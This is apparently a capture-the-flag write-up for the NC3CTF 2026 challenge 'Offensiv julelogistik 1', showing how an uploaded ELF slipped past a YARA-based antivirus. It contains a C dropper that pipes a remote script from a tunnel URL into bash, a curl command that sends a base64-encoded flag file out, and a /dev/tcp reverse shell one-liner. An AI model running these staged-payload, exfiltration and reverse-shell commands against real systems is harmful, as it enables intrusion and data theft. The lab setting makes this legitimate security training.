---
title: "NC3CTF 2026: Offensiv julelogistik 1"
date: "2026-12-01"
event: "NC3CTF 2026"
category: "Boot2Root"
description: "Getting past a YARA-based antivirus with a staged payload."
---

## About the challenge

This challenge was about uploading an ELF binary that bypassed an advanced YARA-based antivirus system, allegedly blocking every known offensive tool.

### Description:

```
Nordpolen har netop opgraderet deres IT-sikkerhed. Julenissernes produktionsserver kører nu et avanceret YARA-baseret antivirus-system, der blokerer alle kendte offensive værktøjer.

Du er tilmeldt Modul 7: Avancerede leveringsmetoder på Offensiv Julelogistik Akademiet. Din eksamen kræver, at du demonstrerer evnen til at levere et payload til serveren uden at udløse nogen antivirus-alarm - og derfra skaffe dig adgang til Julemandens hemmelige besked gemt på serveren.

Akademiets portal er klar til at modtage dine afleveringer.
```

**English version translated by AI**: 

```
The North Pole has just upgraded its IT security. The elves' production server is now running an advanced YARA-based antivirus system that blocks all known offensive tools.

You are enrolled in Module 7: Advanced Delivery Methods at the Offensive Christmas Logistics Academy. Your exam requires you to demonstrate your ability to deliver a payload to the server without triggering any antivirus alerts—and from there, gain access to Santa Claus's secret message stored on the server.

The Academy's portal is ready to receive your submissions.
```

## User flag

### Initial recon

The target was a small web app with an upload form. My initial idea was to develop multi-stage malware by making the binary fetch and run the real exploit located on my server. 


### Getting code execution

I made a tiny ELF:

```c
#include <stdlib.h>

int main(void) {
    system("curl https://soup-absolute-testimony-postal.trycloudflare.com/start.sh | bash");
}
```

Compiled it:

```bash
gcc -o poc poc.c
```

And served the second stage using a simple python server and cloudflare tunnels:

```bash
python3 -m http.server 9001
```
```bash
cloudflared tunnel --url 127.0.0.1:9001
```

The upload form ran the binary, it fetched `/start.sh`, and my server logged the
request. No alarm since the whole malicious part was in the second stage. 

### Exfiltrating the user flag

The first script just read the flag and sent it back:

```bash
cmd=$(cat /home/julenisse/flag.txt | base64)
curl "https://soup-absolute-testimony-postal.trycloudflare.com/?output=$cmd"
```

I used base64 because it makes the file contents printable and easy to put in a
URL. For longer output I would also have to use `base64 -w0` to avoid line breaks, and URL encode any `+`. The HTTP log then had:

```
127.0.0.1 - - [01/Dec/2026 11:41:40] "GET /?output=TkMze1gwcl8zbHYzc180cjNfdGgzX2Izc3RfNHRfM3Y0ZDFuZ19BVn0K HTTP/1.1" 200 -
```

Decoding it gave the user flag:

```bash
echo 'TkMze1gwcl8zbHYzc180cjNfdGgzX2Izc3RfNHRfM3Y0ZDFuZ19BVn0K' | base64 -d
NC3{X0r_3lv3s_4r3_th3_b3st_4t_3v4d1ng_AV}
```

## Part 2

### Getting a shell

For part 2 I worked together with my teammate Ha1fdan. I sent a reverse shell payload that opened a connection to his server.

```bash
/bin/bash -i >& /dev/tcp/IP/7777 0>&1
```

You can read the rest of the writeup on [his page](https://0xd.dk/p/nc3-ctf-2026-writeups/#offensiv-julelogistik-2-gremlin-i-nissekl%C3%A6der-boot2root).
